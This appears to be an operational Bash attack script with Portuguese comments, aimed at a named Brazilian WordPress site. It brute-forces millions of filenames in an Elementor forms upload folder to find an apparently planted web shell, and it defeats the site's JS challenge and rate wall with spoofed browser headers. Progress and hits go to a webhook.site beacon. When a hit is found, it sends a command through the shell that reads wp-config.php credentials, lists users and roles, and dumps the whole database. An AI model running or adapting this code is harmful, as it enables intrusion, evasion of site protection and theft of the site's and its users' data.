#!/usr/bin/env bash
# sweep5g - ENGINE DE CICLOS ponderado: UM job cobre OS 3 prefixos proporcionalmente.
#   3 decks embaralhados: ua=6b181c03 ub=6b17beec uc=6b181bf0 (0..999999 + shuf).
#   Lote = 40 URLs = 24 ua + 10 ub + 6 uc (caps quando um deck esgota: wa=min(24,N-la) etc).
#   Atribuicao por prefixo via url_effective do curl -w (curl -Z nao garante ordem de saida).
#   Muro e por-IP: degen>=3 -> modo sonda (sleep 90 + calib + wallbreak probes 5/12);
#   probes > 25 sem lift -> "WALL PERSISTE -> DEADIP abort" (exit 1, slot livre p/ requeue).
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgs5g; mkdir -p "$OUT"
IDX="${1:-0}"
N=1000000
TBUDGET=5400
PROBE_MAX=25
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/s5g.log"; }
beacon(){ curl -s --max-time 8 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }
HDR=(-H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
     -H "Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7"
     -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
     -H "sec-ch-ua-mobile: ?0" -H 'sec-ch-ua-platform: "Windows"'
     -H "Sec-Fetch-Site: same-origin" -H "Sec-Fetch-Mode: navigate" -H "Sec-Fetch-Dest: document"
     -H "Upgrade-Insecure-Requests: 1")

calibpair(){
  local pi pd
  pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}index.php/")
  pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}deadbeef0.php/")
  echo "$pi $pd"
}

# fluxo JS EXATO do desafio: pagina (cookie) -> ext.js -> cjs -> md5 -> sleep 3 -> POST c/ cookie -> page
wallbreak(){
  curl -s -c "$OUT/wj3.txt" -o "$OUT/page.html" --max-time 15 -A "$UA" "$BASE/" 2>/dev/null
  unlock
  CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  [[ -z "$CJS" ]] && CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/page.html" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  MD5=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
  sleep 3
  curl -s -b "$OUT/wj3.txt" -c "$OUT/wj3.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
  local pi
  pi=$(curl -s -b "$OUT/wj3.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  log "wallbreak: page=$pi cjs=${CJS:-none}"
  [[ "$pi" == "200" ]]
}

warmup(){
  for r in $(seq 1 20); do
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E1 page=200 rodada $r"; return 0; }
    unlock; sleep 0.3
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E2 script+page=200 rodada $r"; return 0; }
    CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
    if [[ -n "$CJS" ]]; then
      MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
      curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
      pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E3 md5+page=200 rodada $r"; return 0; }
    fi
    MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E4 seq=200 rodada $r"; return 0; }
    for k in $(seq 1 12); do
      pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 12 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E5 brute=200 rodada $r k=$k"; return 0; }
    done
    sleep 0.4
  done
  return 1
}

log "=== S5G START idx=$IDX (3 prefixos ponderados: A=6b181c03 B=6b17beec C=6b181bf0) ==="
beacon "s5g-start idx=$IDX ts=$(date -u +%s)"
if ! warmup; then log "WARMUP FALHOU - abort"; beacon "s5g-dead idx=$IDX warmup=fail"; exit 1; fi
read -r pi pd < <(calibpair)
log "calib: existe=$pi ausente=$pd"
if [[ "$pi" != "200" || "$pd" != "404" ]]; then
  log "calib ruim - wallbreak + recalib"
  wallbreak
  read -r pi pd < <(calibpair)
  log "recalib: existe=$pi ausente=$pd"
  [[ "$pi" != "200" || "$pd" != "404" ]] && { log "CALIB RUIM - abort"; beacon "s5g-dead idx=$IDX"; exit 1; }
fi

awk -v p="6b181c03" -v f="$FORMS" 'BEGIN{for(i=0;i<1000000;i++) printf "%s%s%05x.php/\n", f, p, i}' > /tmp/rvgs5g_ua.txt
awk -v p="6b17beec" -v f="$FORMS" 'BEGIN{for(i=0;i<1000000;i++) printf "%s%s%05x.php/\n", f, p, i}' > /tmp/rvgs5g_ub.txt
awk -v p="6b181bf0" -v f="$FORMS" 'BEGIN{for(i=0;i<1000000;i++) printf "%s%s%05x.php/\n", f, p, i}' > /tmp/rvgs5g_uc.txt
shuf /tmp/rvgs5g_ua.txt -o /tmp/rvgs5g_ua.txt
shuf /tmp/rvgs5g_ub.txt -o /tmp/rvgs5g_ub.txt
shuf /tmp/rvgs5g_uc.txt -o /tmp/rvgs5g_uc.txt
log "decks embaralhados ($N cada; lote=12A+5B+3C)"

hitUrl=""
drawn=0; t0=$(date +%s); nb=0
la=0; lb=0; lc=0
degen=0; wall=0; probes=0; cycles=0
PACING=0.15
T200=0; T404=0; T403=0; T000=0; TOther=0
A200=0; A404=0; B200=0; B404=0; C200=0; C404=0

while (( la < N || lb < N || lc < N )); do
  el=$(( $(date +%s) - t0 )); (( el > TBUDGET )) && { log "orcamento estourado ($el s)"; break; }

  if (( wall )); then
    probes=$((probes+1))
    sleep 90
    read -r pi pd < <(calibpair)
    if [[ "$pi" == "200" && "$pd" == "404" ]]; then
      log "WALL LIFTED: probe=$probes cycle=$((cycles+1)) -> retoma fast+"
      wall=0; probes=0; degen=0; cycles=$((cycles+1))
      continue
    fi
    log "wall probe=$probes idx=$pi dead=$pd"
    if (( probes == 5 )) || (( probes == 12 )); then
      wallbreak && { wall=0; probes=0; degen=0; cycles=$((cycles+1)); log "WALLBREAK OK cycle=$cycles -> retoma"; }
    fi
    if (( probes > PROBE_MAX )); then
      log "WALL PERSISTE probes=$probes -> DEADIP abort"
      beacon "s5g-deadip idx=$IDX probes=$probes drawn=$drawn"
      exit 1
    fi
    continue
  fi

  wa=36; (( la + wa > N )) && wa=$((N-la))
  wb=10; (( lb + wb > N )) && wb=$((N-lb))
  wc=6;  (( lc + wc > N )) && wc=$((N-lc))
  (( wa + wb + wc == 0 )) && break

  : > "$OUT/k.cfg"
  if (( wa > 0 )); then
    sed -n "$((la+1)),$((la+wa))p" /tmp/rvgs5g_ua.txt | awk '{printf "url = \"%s\"\n", $0}' >> "$OUT/k.cfg"
    la=$((la+wa))
  fi
  if (( wb > 0 )); then
    sed -n "$((lb+1)),$((lb+wb))p" /tmp/rvgs5g_ub.txt | awk '{printf "url = \"%s\"\n", $0}' >> "$OUT/k.cfg"
    lb=$((lb+wb))
  fi
  if (( wc > 0 )); then
    sed -n "$((lc+1)),$((lc+wc))p" /tmp/rvgs5g_uc.txt | awk '{printf "url = \"%s\"\n", $0}' >> "$OUT/k.cfg"
    lc=$((lc+wc))
  fi

  res=$(curl -s -Z --parallel-max 40 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 \
        --retry 1 --retry-delay 0.3 --retry-all-errors \
        -A "$UA" "${HDR[@]}" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  c200=0; c404=0; r403=0; r000=0; oth=0
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    drawn=$((drawn+1)); code="${ln%% *}"; u="${ln#* }"
    case "$u" in
      *6b181c03*) pf=A;;
      *6b17beec*) pf=B;;
      *6b181bf0*) pf=C;;
      *)          pf=X;;
    esac
    case "$code" in
      200) c200=$((c200+1)); T200=$((T200+1));
        case $pf in A) A200=$((A200+1));; B) B200=$((B200+1));; C) C200=$((C200+1));; esac
        if [[ -z "$hitUrl" ]]; then
          b2=$(curl -s --max-time 20 -A "$UA" "$u" | head -c 2000)
          if [[ "$b2" == *"RVG-POC"* ]]; then hitUrl="$u"; fi
        fi;;
      404) c404=$((c404+1)); T404=$((T404+1));
        case $pf in A) A404=$((A404+1));; B) B404=$((B404+1));; C) C404=$((C404+1));; esac;;
      403) r403=$((r403+1)); T403=$((T403+1));;
      000) r000=$((r000+1)); T000=$((T000+1));;
      *)   oth=$((oth+1)); TOther=$((TOther+1));;
    esac
  done <<< "$res"
  nb=$((nb+1))
  log "b=$nb drawn=$drawn A200=$A200 A404=$A404 B200=$B200 B404=$B404 C200=$C200 C404=$C404 403=$r403 000=$r000 oth=$oth wall=$wall degen=$degen"

  if (( c200 + c404 > 0 )); then
    degen=0
  else
    degen=$((degen+1))
    if (( degen >= 3 )); then
      wall=1; probes=0
      log "WALL: degen x3 no b=$nb drawn=$drawn -> modo sonda (90s)"
    fi
  fi
  (( nb % 128 == 0 )) && {
    el=$(( $(date +%s) - t0 )); rate=0; (( el > 0 )) && rate=$(awk "BEGIN{printf \"%.2f\", $drawn/$el}")
    beacon "s5g-prog idx=$IDX drawn=$drawn 200=$T200 404=$T404 403=$T403 000=$T000 oth=$TOther rate=$rate wall=$wall"
  }
  [[ -n "$hitUrl" ]] && break
  sleep "$PACING"
done

log "FINAL idx=$IDX drawn=$drawn A404=$A404 B404=$B404 C404=$C404 200=$T200 404=$T404 403=$T403 000=$T000 cycles=$cycles wall=$wall batches=$nb"
log "SPLIT idx=$IDX A200=$A200 B200=$B200 C200=$C200 la=$la lb=$lb lc=$lc"

if [[ -n "$hitUrl" ]]; then
  log "HIT CONFIRMADO $hitUrl (drawn=$drawn)"
  beacon "s5g-HIT idx=$IDX url=$hitUrl drawn=$drawn"
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  log "dump ?c= (max 300s)..."
  curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  nb2=$(wc -c < "$OUT/rvg_dump_raw.txt")
  log "dump ?c=: $nb2 bytes"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt"; then
    log "fallback ?d=1 (mysqli)"
    curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    nb2=$(wc -c < "$OUT/rvg_dump_raw.txt")
    log "dump mysqli: $nb2 bytes"
  fi
  beacon "s5g-done idx=$IDX url=$hitUrl ts=$(date -u +%s)"
  log "===== S5G FECHADO (HIT) ====="
else
  log "S5G ALLMISS idx=$IDX drawn=$drawn"
  beacon "s5g-allmiss idx=$IDX drawn=$drawn"
fi